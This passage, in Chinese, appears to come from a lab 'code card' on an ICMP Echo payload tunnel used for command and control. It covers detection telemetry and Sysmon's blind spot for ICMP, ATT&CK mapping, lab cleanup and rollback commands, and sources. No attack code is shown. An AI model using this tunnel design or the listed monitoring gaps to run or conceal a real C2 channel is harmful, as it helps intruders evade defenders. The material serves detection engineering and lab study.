  开启放行日志后，同一源/目的 IP 对会在放行记录里按周期成簇出现，但日志**不含 ICMP payload**，只能佐证通信存在与防火墙动作，不能单独证明 magic 内容。注意区分「高级安全 Windows 防火墙」事件日志中的事件 ID 2004/2005/2006：它们记录的是**防火墙规则/策略配置变更**（例如你上面执行 `netsh` 改日志或临时加放行规则的时刻），不是每次 ICMP 包的放行事件，参见 [Windows日志分析 README](../../../../检测响应/Windows日志分析/README.md)。
- **Sysmon 不记录 ICMP（必须写明的遥测盲区）**：**Sysmon 不记录 ICMP Echo 流量**——Sysmon 网络连接事件 ID 3（NetworkConnect）针对 TCP/UDP 套接字连接审计（默认配置下且常被禁用），不会为 `IcmpSendEcho` 或 Go 原始套接字的 ICMP 包产生 `DestinationPort`、`Protocol` 对应的 ICMP 事件；Sysmon 也没有任何记录 ICMP 载荷的事件 ID。因此本通道在终端上产生的 Sysmon 痕迹只有外围进程与模块事件：① ID 1（ProcessCreate）：客户端 `ICMP_Echo载荷隧道.exe` 或 Go 服务端进程的 `Image`、`CommandLine`（可见 `--icmp-server-ip`/`--config` 等参数）、`Hashes`、`ParentImage`、`User`（若管理员运行，`User`/`IntegrityLevel` 为提权上下文；Sysmon 1 是否记录完整提升上下文随版本配置而定）；② ID 7（ImageLoad，需配置开启）：客户端加载 `iphlpapi.dll`（或链接 `icmp.lib` 时的 `icmp.dll`）的 `ImageLoaded`、`Image`、`Signed`；③ ID 11（FileCreate）：仅在人工创建 `cskf.json` 或用 `2> client.jsonl` 重定向日志落盘时记录路径。Sysmon ID 3/8/10 在本流程不应作为命中前提——不要因为「没有 Sysmon 3」就判定通道不存在。字段与配置口径见 [Sysmon日志采集 README](../../../../检测响应/Sysmon日志采集/README.md) 与 [Sigma规则 README](../../../../检测响应/Sigma规则/README.md)（Sigma 主机网络连接规则同样覆盖不到 ICMP）。Linux 服务端侧可用原始套接字创建审计（如 eBPF tracepoint `sock:inet_sock_set_state` 对 ICMP 覆盖有限，raw socket 系统调用审计 `socket(AF_INET, SOCK_RAW, IPPROTO_ICMP)` 或进程 `execve` 审计）补盲，但同样需内核审计配置，具体 hook 点**写卡时回填**。
- **ATT&CK 与库内映射回填**：主技术编号为 **T1095 Non-Application Layer Protocol**（命令与控制战术，<https://attack.mitre.org/techniques/T1095/>）——ICMP 属于 IP 层非应用层协议，把控制/任务数据放入 Echo 载荷而不使用应用层协议正是该类形态；与隧道化封装手法相关的 **T1572 Protocol Tunneling**（<https://attack.mitre.org/techniques/T1572/>）可作扩展对照（是否同时标 T1572 取决于分析方法，写卡按清单行以 T1095 为主回填）。库内衔接资料：[C2流量与协议特征 检测映射](../../C2流量与协议特征/检测映射.md)（观测层次、Suricata/Zeek 方向与 §4 盲区写法）、[网络检测与协议日志 检测映射](../../../../检测响应/检测工程与证据/网络检测与协议日志/检测映射.md)（Suricata/Zeek/Sigma 三位一体与 `community_id` 关联思路；注意 Community ID 对 ICMP 的哈希输入包含 type/code 而非 TCP/UDP 端口，跨引擎外键需验证 ICMP 支持，**写卡时回填**）、[控制通道审计隔离与停止条件](../../控制通道审计隔离与停止条件.md)（隔离网段、出站限制与停止回滚）、[Suricata流量检测 README](../../../../检测响应/Suricata流量检测/README.md)、[Sysmon日志采集 README](../../../../检测响应/Sysmon日志采集/README.md)。库内目前尚无 ICMP Echo 通道专属 Sigma/Suricata 规则条目与本卡实测误报白名单，对应规则文件路径、阈值（窗口内包数、周期容差）与 T1095 本地规则映射 ID **写卡时回填**。

## 清理与回滚

- **停止两端进程与确认句柄/socket 释放**：前台运行时客户端按 Ctrl+C/Ctrl+Break（200ms 内唤醒，`IcmpHandleGuard` 析构调 `IcmpCloseHandle`），Go 服务端按 Ctrl+C 或发送 SIGTERM/SIGINT（`serveLoop` 在 ≤1s 读截止内退出并由 `defer rawPC.Close()` 关闭监听 socket）。异常残留时只针对**自建的测试进程**结束：Windows 管理员终端执行 `taskkill /IM ICMP_Echo载荷隧道.exe /F`，Linux 靶场执行 `pkill -x ICMP_Echo载荷隧道.server`（或按启动记录的 PID 核对命令行后 `kill`）；用 `tasklist | findstr ICMP_Echo` 或 `ps -ef | grep ICMP_Echo` 确认无残留进程。
- **删除编译产物、临时模块与日志**：删除 `ICMP_Echo载荷隧道.exe`、`ICMP_Echo载荷隧道.obj`、服务端二进制 `ICMP_Echo载荷隧道.server`（及 Windows 下 `.server.exe`）、为构建服务端临时创建的目录（含 `go.mod`、`go.sum`、临时 `ICMP_Echo载荷隧道.go` 副本或离线 vendor 副本）、`cskf.json`、重定向的 `client.jsonl`/`server.jsonl` 日志。核对仓库目录只保留本卡 Markdown，不残留二进制、PCAP、ETL 或配置。
- **清除临时环境变量**：清除当前会话临时设置的 `CSKF_CONFIG`、`CSKF_ICMP_SERVER_IP`、`CSKF_ICMP_TIMEOUT_MS`、`CSKF_ICMP_MAX_PAYLOAD`、`CSKF_LISTEN_HOST`、`CSKF_LOG_LEVEL`。PowerShell：`Remove-Item Env:CSKF_ICMP_SERVER_IP` 等逐项删除（或新开会话验证 `Get-ChildItem Env:CSKF_*` 为空）；Bash：`unset CSKF_CONFIG CSKF_ICMP_SERVER_IP CSKF_ICMP_TIMEOUT_MS CSKF_ICMP_MAX_PAYLOAD CSKF_LISTEN_HOST CSKF_LOG_LEVEL`。程序不写注册表、不安装服务、不建计划任务。
- **回滚防火墙与抓包改动**：若测试时新增了 ICMP 放行规则（例如自建规则名 `CSKF-Lab-ICMP`），用 `netsh advfirewall firewall delete rule name="CSKF-Lab-ICMP"` 删除并用 `netsh advfirewall firewall show rule name="CSKF-Lab-ICMP"` 确认无返回；若执行过 `netsh advfirewall set allprofiles logging allowedconnections enable`，按测试前备份的原值恢复（原关闭则 `disable`，改过整体策略用管理员权限 `netsh advfirewall import .\advfirewall-before.wfw` 还原，或还原测试 VM 快照），随后用 `netsh advfirewall show allprofiles logging` 复核。抓包结束后确认 `pktmon status` 不再处于采集状态，删除临时 `PktMon.etl`、`lab.pcap`、`lab.txt` 与含现场信息的 `advfirewall-before.wfw`（若抓包/配置备份中含测试环境地址或拓扑，一并删除或按靶场规范脱敏后再归档）。若是 Linux 侧临时用 `iptables`/`nftables` 规则抑制内核自动 ICMP 应答，按添加时的规则句柄精确删除，不要清空既有防火墙表。
- **回滚 Linux 权限与 sysctl 改动**：若执行过 `setcap cap_net_raw+ep ./ICMP_Echo载荷隧道.server`，删除该测试二进制即同时移除文件 capability，或用 `setcap -r ./ICMP_Echo载荷隧道.server` 清除并以 `getcap ./ICMP_Echo载荷隧道.server` 复验输出为空（删除整个临时构建目录最彻底）。若为了看纯净应答改过 `net.ipv4.icmp_echo_ignore_all=1` 或 `net.ipv4.ping_group_range`，按测试前 `sysctl -n` 记录的原值恢复（常见原值分别为 `0` 和内核发行版默认区间）并执行 `sysctl -w` 写回，再以 `sysctl -n net.ipv4.icmp_echo_ignore_all` 等命令确认已复原；用普通非特权用户 `ping -c 1 127.0.0.1` 复验系统常规回环 ping 恢复正常。
- **整体回滚与复验**：优先使用测试 VM 快照回滚到实验前状态；不做快照时按上面逐项执行后，在隔离靶场抓包工具（`tshark -i <隔离网卡> -f icmp` 只读监听数秒）确认本卡源/目的 IP 对之间不再有周期性 `CSKF` magic Echo 包，同时普通运维 ping 或预期系统 ICMP 行为未被误封。

## 来源与许可

### 库内文件

- [数据契约](../../../../../项目文档/数据契约.md)：代码卡卡头 7 字段、分段代码单元、退出码与收尾四节要求。
- [写作规范](../../../../../项目文档/写作规范.md)：写法与「详尽注释」要求。
- [代码卡组装公共约定](../../../../../项目文档/代码卡组装/公共约定.md)（R-C2X-D02）：四层配置注入优先级、固定占位符表、JSON Lines 字段与脱敏、退出码 0–4 与 `E_*` 短码、第 7.1 节分段/注释规则与第 8 节依赖基线。
- [协议与帧格式约定](../协议与帧格式约定.md)（R-C2X-D03）：信封与分片口径参照及非 D03 信封通道的差异说明原则（本卡为自定义二进制帧，不实现 D03 信封）。
- [基于 WinSock 的原始 HTTP/1.1 beacon](原始HTTP11_beacon.md)（同目录 R-C2X-52）与 [HTTP 头与 Cookie 隐写任务通道](头部Cookie隐写通道.md)（同目录 R-C2X-56）：双端（C++ 客户端 + Go 服务端）分段归属、失败分支表与 `文档核对` 证据状态写法参考。
- [RED-C2X-HANDOFF.md](../../../../../RED-C2X-HANDOFF.md)：R-C2X-63 需求行（调用链、`IcmpSendEcho` 参数、帧布局、重传换 seq、Go `x/net/icmp`+`ipv4.NewPacketConn` 服务端、权限与检测观测）。
- [C2流量与协议特征 检测映射](../../C2流量与协议特征/检测映射.md)、[网络检测与协议日志 检测映射](../../../../检测响应/检测工程与证据/网络检测与协议日志/检测映射.md)、[机制与源码拆解](../../../../检测响应/检测工程与证据/网络检测与协议日志/机制与源码拆解.md)、[Zeek连接DNS与TLS脚本拆解](../../../../检测响应/检测工程与证据/网络检测与协议日志/拆解注释/Zeek连接DNS与TLS脚本拆解.md) 与归档 [conn_main.zeek](../../../../检测响应/检测工程与证据/网络检测与协议日志/上游原文/zeek/conn_main.zeek)：Suricata/Zeek 检测方向、ICMP 在 `conn.log` 与 `conn_state` 中的表示。
- [Suricata流量检测 README](../../../../检测响应/Suricata流量检测/README.md)、[网络入侵检测 README](../../../../检测响应/网络入侵检测/README.md)、[Sysmon日志采集 README](../../../../检测响应/Sysmon日志采集/README.md)、[Windows日志分析 README](../../../../检测响应/Windows日志分析/README.md)、[Sigma规则 README](../../../../检测响应/Sigma规则/README.md)、[控制通道审计隔离与停止条件](../../控制通道审计隔离与停止条件.md)：规则/日志字段入口、Sysmon 覆盖边界与隔离靶场回滚约束（均静态阅读）。

### 官方文档与标准

以下条目按官方公开文档的已知 API/协议事实与版本号做静态核对；本次未重新联网抓取页面、未下载二进制，整理日期 2026-12-23。

| 标题 | 发布者 | 原始地址 | 版本/核对范围 | 许可 |
| --- | --- | --- | --- | --- |
| IcmpSendEcho function (icmpapi.h)；IcmpCloseHandle function；ICMP API | Microsoft | <https://learn.microsoft.com/en-us/windows/win32/api/icmpapi/nf-icmpapi-icmpsendecho> ；<https://learn.microsoft.com/en-us/windows/win32/api/icmpapi/nf-icmpapi-icmpclosehandle> ；<https://learn.microsoft.com/en-us/windows/win32/api/>（`IcmpCreateFile` 文档入口，按标题检索） | Windows SDK 10.0.22621；核对 `IcmpSendEcho` 参数顺序、`Timeout` 毫秒、`ReplySize` 建议余量、返回值为应答数、失败时 `GetLastError`、`ICMP_ECHO_REPLY` 字段与 `IP_SUCCESS`；`IcmpCreateFile` 精确头文件子页路径按 SDK 头 `iphlpapi.h`/`icmpapi.h` 核对 | 文档 CC BY 4.0（API 事实引用） |
| Raw Sockets（`SOCK_RAW` 权限与限制）；pktmon 文档 | Microsoft | <https://learn.microsoft.com/en-us/windows/win32/winsock/raw-sockets-2> ；<https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/pktmon> | Windows 10/11；管理员与原始套接字限制、pktmon ETL 与 PCAP 转换机制（`pktmon` 子参数以本机 `--help` 复核） | 文档 CC BY 4.0 |
| Windows Firewall with Advanced Security 日志与事件；Sysmon 事件文档 | Microsoft | <https://learn.microsoft.com/en-us/windows/security/operating-system-security/network-security/windows-firewall/> ；<https://learn.microsoft.com/en-us/windows/security/operating-system-security/sysmon/sysmon-events> | `pfirewall.log` 丢弃/放行日志开关、2004–2006 为规则配置事件；Sysmon 事件 ID 1/3/7/11 的覆盖对象（Sysmon 不记录 ICMP 包内容） | 文档 CC BY 4.0 |
| RFC 792: Internet Control Message Protocol | IETF | <https://www.rfc-editor.org/rfc/rfc792> | STD 5（1981-09）；Echo (type 8) / Echo Reply (type 0)、Code 0、Checksum、Identifier/Sequence Number 与 Data 回显语义 | IETF RFC（未复制正文） |
| RFC 8259: The JavaScript Object Notation (JSON) Data Interchange Format | IETF | <https://www.rfc-editor.org/rfc/rfc8259> | STD 90（2017-12）；UTF-8、字符串转义、数字语法与对象语法 | IETF RFC（未复制正文） |
| Go `golang.org/x/net/icmp` 与 `golang.org/x/net/ipv4` 包文档 | Go Authors | <https://pkg.go.dev/golang.org/x/net/icmp> ；<https://pkg.go.dev/golang.org/x/net/ipv4> | 锁定模块 `golang.org/x/net v0.24.0`（兼容 Go 1.21）；核对 `icmp.ParseMessage(protocol int, b []byte)`、`icmp.Message.Marshal(psh []byte)`、`icmp.Echo{ID,Seq,Data}`、`ipv4.NewPacketConn`、`ipv4.PacketConn.ReadFrom`（4 返回值，剥离 IP 头）与 `WriteTo`（3 参数、2 返回值）签名 | BSD-3-Clause（仅按 API 签名引用，未复制实现） |
| Linux ping sockets（`udp4` 非特权 ICMP）与 `net.ipv4.ping_group_range` | Linux man-pages / kernel | <https://man7.org/linux/man-pages/man7/packet.7.html>（raw socket 综述入口） | Linux `CAP_NET_RAW` 与 ping socket 权限模型概述；`ping_group_range` 具体 procfs 文档路径以目标内核版本 `Documentation/networking/ip-sysctl.rst` 为准 | man-pages 文档许可（机制引用） |
| ATT&CK T1095 Non-Application Layer Protocol；T1572 Protocol Tunneling | The MITRE Corporation | <https://attack.mitre.org/techniques/T1095/> ；<https://attack.mitre.org/techniques/T1572/> | 命令与控制战术技术编号、名称与适用边界（编号与名称作出处标注） | CC BY-SA 4.0 |

### 许可

本卡文字与所附 C++17、Go 源码均为项目原创内容，采用 MIT 许可（项目补写），编写日期 2026-12-23。`golang.org/x/net` 归 Go Authors 所有，按其 BSD-3-Clause 许可使用，本卡只调用其公开 API、未复制其实现代码。RFC 文档归 IETF 及其权利方、Microsoft API/系统文档归 Microsoft（文档 CC BY 4.0）、MITRE ATT&CK 编号与名称归 The MITRE Corporation（CC BY-SA 4.0），均仅作出处标注与事实核对。文中所有 IP、时间戳、任务字符串、规则 SID 与 magic 均为隔离靶场虚构测试值或公开协议常量，不含真实 C2 地址、令牌、凭据或密钥。

取得/编写日期：2026-12-23。

